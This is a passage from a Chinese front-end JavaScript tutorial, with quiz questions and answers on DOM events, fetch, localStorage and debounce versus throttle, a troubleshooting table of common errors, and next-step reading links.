   B. `e.target` 是 `#inner`，`e.currentTarget` 是 `#outer`
   C. `e.target` 是 `#outer`，`e.currentTarget` 是 `#inner`
   D. 事件不触发，因为没给 `#inner` 绑

4. 哪个事件**不冒泡**？
   A. `click`　B. `input`　C. `focus`　D. `submit`

5. 关于 `fetch`，正确的是：
   A. 返回 404 时 Promise 会 reject
   B. `res.json()` 可以重复调用
   C. 返回 500 时 `res.ok` 为 `false`
   D. `fetch` 是同步的，会阻塞主线程

6. `localStorage.setItem('list', [{id:1}])` 之后 `getItem('list')` 得到什么？
   A. 原数组　B. `"[object Object]"`　C. `"[]"`　D. `null`

7. **开放题**：待办清单的删除按钮为什么用事件委托，而不是渲染时逐个绑？说出两个理由，并说明坚持逐个绑时新增一条之后必须补做什么。

8. **开放题**：防抖与节流各适合什么场景？搜索框用哪个、滚动加载用哪个？用反了会出什么现象？

<details>
<summary>点击查看答案</summary>

1. **D** —— NodeList 没有 `map`，要 `[...list].map()`。
2. **B** —— 其余三项都会触发 HTML 解析，构成 XSS。
3. **B** —— 冒泡到 `#outer` 时执行监听器，但 `target` 永远是最初被点的元素。
4. **C** —— `focus`/`blur`/`mouseenter`/`mouseleave` 不冒泡；要监听得用 `focusin`/`focusout` 或捕获阶段。
5. **C** —— `res.ok` 在 200–299 为 `true`；`fetch` 只在网络层失败时 reject；body 只能读一次；`fetch` 是异步的。
6. **B** —— Storage 只存字符串，数组里套对象被转成 `"[object Object]"`，正确做法是 `JSON.stringify`。
7. ① 监听器从 N 个降到 1 个，长列表省内存；② 新增行不用重新绑定，事件会冒泡到父级。坚持逐个绑就必须在**每次 `render()` 之后重新遍历绑定**，还容易漏掉解绑旧节点，导致同一条被删两次。
8. 防抖：输入框搜索、resize 结束后的重算——只关心最后状态。节流：滚动加载、鼠标移动、拖拽——要持续响应但降频。搜索框用节流等于"每个打字阶段都发请求"，没优化；滚动用防抖会"滚动中什么都不加载、停下才加载"，像卡死。

</details>

## 14. 卡住了怎么办

| 报错 / 现象 | 原因 | 解法 |
|---|---|---|
| `Cannot read properties of null` | `querySelector` 没找到，返回 `null` | 检查选择器（`#` / `.` 别弄反）；给脚本加 `defer` 或放到 `</body>` 前 |
| `xxx.map is not a function` | 拿到的是 NodeList / HTMLCollection | `[...list].map()` 或 `Array.from(list)` |
| 点按钮后页面刷新、数据没了 | 按钮在 `<form>` 里，`type` 默认是 `submit` | 监听 `submit` 并 `preventDefault()`；或给按钮加 `type="button"` |
| 新增的条目点删除没反应 | 监听器是渲染前逐个绑的，新节点没有 | 改成父级委托 + `closest('.del')` |
| `blocked by CORS policy` | 跨源请求被同源策略拦 | 开发期用 Vite `server.proxy`，见 [[06-工程化与前端项目实战]] |
| fetch 不报错但页面空白 | 接口 404，`fetch` 不 reject，你没查 `res.ok` | `if (!res.ok) throw new Error('HTTP ' + res.status)` |
| 刷新后待办全丢 | 只改内存数组，没写 storage 或没序列化 | 每次修改后 `saveTodos()`，读时 `JSON.parse` |
| 中文输入法搜索触发两次 | 拼音过程也触发 `input` | 判断 `e.isComposing`，或用 `compositionend` 事件 |

## 15. 延伸

1. 下一章：[[05-Vue 3 入门]]。本节那 130 行"改数组 → 重新渲染"在 Vue 里被压到 30 行左右，还不用手写 `render()`。**先手写过，你才知道框架替你做了什么。**
2. 收藏 [MDN 的 DOM 文档](https://developer.mozilla.org/zh-CN/docs/Web/API/Document_Object_Model)，遇到不认识的属性先查它，别搜二手博客。
3. 小验证：随便打开一个新闻站，在 Console 里用 `querySelectorAll` 把标题全抓出来打印。抓不到就说明选择器还不熟。
